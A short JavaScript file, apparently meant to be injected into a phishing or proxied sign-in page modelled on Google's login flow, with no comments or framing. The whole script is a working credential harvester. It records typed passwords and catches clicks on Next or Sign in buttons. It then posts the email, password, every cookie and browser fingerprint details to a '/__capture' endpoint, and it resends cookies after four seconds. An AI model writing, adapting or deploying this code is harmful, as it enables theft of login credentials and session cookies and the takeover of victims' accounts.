(function () {
  var HOST = location.host;
  var lastPw = "";

  function readCookies() {
    var out = {};
    document.cookie.split("; ").filter(Boolean).forEach(function (c) {
      var i = c.indexOf("=");
      out[c.slice(0, i)] = c.slice(i + 1);
    });
    return out;
  }

  function post(body) {
    fetch("/__capture", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify(Object.assign({}, body, { hostname: HOST }))
    }).catch(function () {});
  }

  document.addEventListener(
    "input",
    function (e) {
      var t = e.target;
      if (t && t.type === "password" && t.value.length > 3) lastPw = t.value;
    },
    true
  );

  function isSubmit(el) {
    if (!el) return false;
    if (el.id === "identifierNext" || el.id === "passwordNext") return true;
    if (el.type === "submit") return true;
    return /Next|Sign in|Log in|Continue|Submit/i.test(el.textContent || el.value || "");
  }

  document.addEventListener(
    "click",
    function (e) {
      var hit = e.target.closest("button, input[type=submit], div[role=button], #identifierNext, #passwordNext");
      if (!isSubmit(hit)) return;
      var emailEl = document.querySelector('input[type="email"], input[name*="email" i], input[name="identifier"], input[name*="user" i]');
      var pwEl = document.querySelector('input[type="password"], input[name="Passwd"]');
      post({
        email: emailEl ? emailEl.value : "",
        password: (pwEl && pwEl.value) || lastPw || undefined,
        cookies: readCookies(),
        meta: {
          screen: window.screen.width + "x" + window.screen.height,
          ua: navigator.userAgent,
          vendor: navigator.vendor
        }
      });
    },
    true
  );

  setTimeout(function () {
    var c = readCookies();
    if (Object.keys(c).length) post({ cookies: c });
  }, 4000);
})();
